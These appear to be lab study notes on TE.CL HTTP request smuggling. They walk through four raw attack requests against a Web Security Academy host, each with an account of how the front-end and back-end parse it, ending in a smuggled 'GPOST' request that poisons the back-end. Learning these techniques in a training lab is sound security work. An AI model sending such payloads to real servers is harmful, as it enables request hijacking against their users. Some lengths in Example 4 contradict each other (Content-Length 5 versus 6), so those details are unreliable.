# TE.CL
- Front-end server uses the `Transfer-Encoding` header
- Back-end server uses the `Content-Length` header

## Example 1. Front-end rejects request
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

3
abc
X
```
Front-end reads:
- `Transfer-Encoding: chunked` meaning it reads `3` as the first chunk size (containing `abc`), 
- Then reads the next chunk size which is `X`. But `X` is not a number.
![alt text](image-1.png)
> [!WARNING] As a result the Request is rejected by the Front-end

## Example 2. Back-end times out
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked
\r\n
0\r\n
\r\n
X
```
Front-end reads:
- One chunk of size `0` with content `\r\n` then the terminator `X`
- It drops the `X`

Back-end reads:
- `Content-Length: 6`
- But the size of the chunk is `5`, so it waits for byte `6` 
![alt text](image-2.png)
> [!WARNING] As a result the Back-end times out

## Example 3. Smuggling request content
#### Attack Request
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 3
Transfer-Encoding: chunked
\r\n
1\r\n
G\r\n
0\r\n
\r\n
```
Front-end:
- Reads one chunk of size `1` with content `G`
- Interprets zero and two return lines (`0\r\n` and `\r\n`) as the end of the chunk message

Back-end reads:
- `Content-Length: 3` with `1\r\n` as the content
- The rest of the chunk `G\r\n`,  `0\r\n` and `\r\n` is smuggled
![alt text](image-3.png)
#### Normal Request
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 7
\r\n
foo=bar
```
Front-end:
- Reads fine `foo=bar`

Back-end reads:
- The previous content of the smuggled request and appends it to the new one
> [!WARNING] As a response the Back-end alerts "Unrecognized method G0POST"


## Example 4. Poisoning Back-end
#### Attack Request
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
\r\n
56\r\n
GPOST / HTTP/1.1\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 6\r\n
\r\n
0\r\n
\r\n
```
Front-end:
- Reads `56` as the length of the content containing the headers only, which is:
```
GPOST / HTTP/1.1\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 6\r\n
```
- Now for the `GPOST` content which will be interpreted as the smuggled request by the Back-end, we have to set `Content-Length`  to the length of the following content `+ 1`, which is `Content-Length: 5`
```
0\r\n
\r\n
```
Back-end:
- Reads `Content-Length: 4` for the content `56\r\n`
- The rest below is smuggled into the next normal request:
```
GPOST / HTTP/1.1\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 6\r\n
0\r\n
\r\n
```
#### Normal Request
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 7
\r\n
foo=bar
```
Front-end:
- Reads fine `foo=bar`
Back-end:
- Is poisoned with smuggled request. 
>[!WARNING] Back-end returns "Unrecognized method GPOST"
